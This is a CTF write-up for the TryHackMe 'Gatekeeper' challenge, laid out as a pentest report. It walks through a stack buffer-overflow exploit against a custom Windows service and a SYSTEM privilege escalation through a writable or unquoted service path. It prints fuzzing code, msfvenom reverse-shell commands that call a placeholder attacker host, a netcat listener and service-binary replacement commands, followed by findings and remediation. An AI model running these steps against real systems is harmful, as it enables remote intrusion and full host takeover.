# Gatekeeper — TryHackMe

**Category:** Windows Exploitation / Custom Service Reverse Engineering | **Difficulty:** Medium | **Type:** CTF Challenge

---

## 1. Executive Summary

Gatekeeper is a two-stage Windows engagement. An initial foothold is gained through a custom network service exposing a buffer-overflow-vulnerable binary, reverse-engineered locally to build a working exploit. From the low-privilege foothold, a Windows service misconfiguration (an insecurely-quoted/writable service binary path) is abused for SYSTEM-level privilege escalation.

**Overall risk: Critical** — remote code execution via custom service, chained to SYSTEM.

## 2. Scope & Methodology
- Port/service enumeration
- Binary acquisition and static/dynamic analysis (Immunity Debugger / x32dbg, `mona.py`)
- Buffer overflow exploit development (bad-char analysis, offset discovery, `EIP` control, shellcode staging)
- Windows privilege escalation via service binary path / unquoted service path abuse

## 3. Technical Walkthrough

### Recon
```bash
nmap -sV -p- <TARGET_IP>
```
Reveals a non-standard, unidentified TCP service alongside SMB — the service banner identifies a custom vulnerable application.

### Binary Acquisition
The service binary is retrievable via an accessible SMB share:
```bash
smbclient //<TARGET_IP>/share -N
get vulnerable_service.exe
```

### Exploit Development
Fuzz the service to confirm a crash:
```python
import socket
s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect((TARGET_IP, PORT))
s.send(b"A" * 5000)
```
With a crash confirmed, standard buffer-overflow methodology applies:
1. **Offset discovery** — `msf-pattern_create` / `pattern_create.rb` to find the exact `EIP` overwrite offset.
2. **Bad character analysis** — send the full byte range (`\x01`-`\xff`) and compare against the debugger's stack view to exclude corrupting bytes.
3. **Find a JMP ESP** (or equivalent) gadget in a non-ASLR/non-DEP module loaded by the binary, via `!mona modules` / `!mona jmp -r esp`.
4. **Shellcode generation**:
```bash
msfvenom -p windows/shell_reverse_tcp LHOST=<ATTACKER_IP> LPORT=4444 -b '\x00\x0a\x0d' -f python
```
5. Assemble the final exploit: padding → `EIP` overwrite with the `JMP ESP` address → NOP sled → shellcode. Send and catch the shell:
```bash
nc -lvnp 4444
```

### Privilege Escalation
Enumerate services for common Windows misconfigurations:
```powershell
wmic service get name,pathname,startmode | findstr /i /v "C:\Windows"
icacls "C:\Path\To\Service\Binary.exe"
```
An unquoted service path with a writable intermediate directory, or a directly-writable service binary, allows replacing the executable (or planting an executable at the ambiguous path-parsing location) with a payload that runs as `SYSTEM` on next service start/restart:
```powershell
msfvenom -p windows/shell_reverse_tcp LHOST=<ATTACKER_IP> LPORT=4445 -f exe -o legit.exe
copy legit.exe "C:\Vulnerable\Path\Service.exe"
sc stop VulnService
sc start VulnService
```

## 4. Findings

| # | Finding | Severity | CVSS 3.1 |
|---|---|---|---|
| F1 | Custom network service with unbounded buffer copy (stack overflow, remote code execution) | Critical | 9.8 |
| F2 | Sensitive/exploitable binaries exposed via world-readable SMB share | Medium | 5.3 |
| F3 | Missing stack protections (no ASLR/DEP on loaded module) enabling reliable exploitation | High | 7.5 |
| F4 | Writable/unquoted Windows service binary path enabling SYSTEM privesc | Critical | 8.8 |

## 5. Remediation
1. Replace the custom service with a memory-safe implementation, or apply bounds checking on all network-input copy operations; enable ASLR/DEP/stack canaries at compile time and don't ship modules that opt out.
2. Restrict SMB share permissions; audit for anonymous/broad-write access.
3. Quote all service binary paths containing spaces; restrict write access to service binary directories to `SYSTEM`/`Administrators` only (`icacls` audit).
4. Apply the principle of least privilege to the service account itself, independent of the binary-path fix, as defense in depth.

## 6. Skills Demonstrated
Manual buffer overflow exploit development (offset/bad-char/gadget/shellcode methodology), `mona.py`/Immunity Debugger workflow, `msfvenom` payload crafting, Windows service misconfiguration privilege escalation.
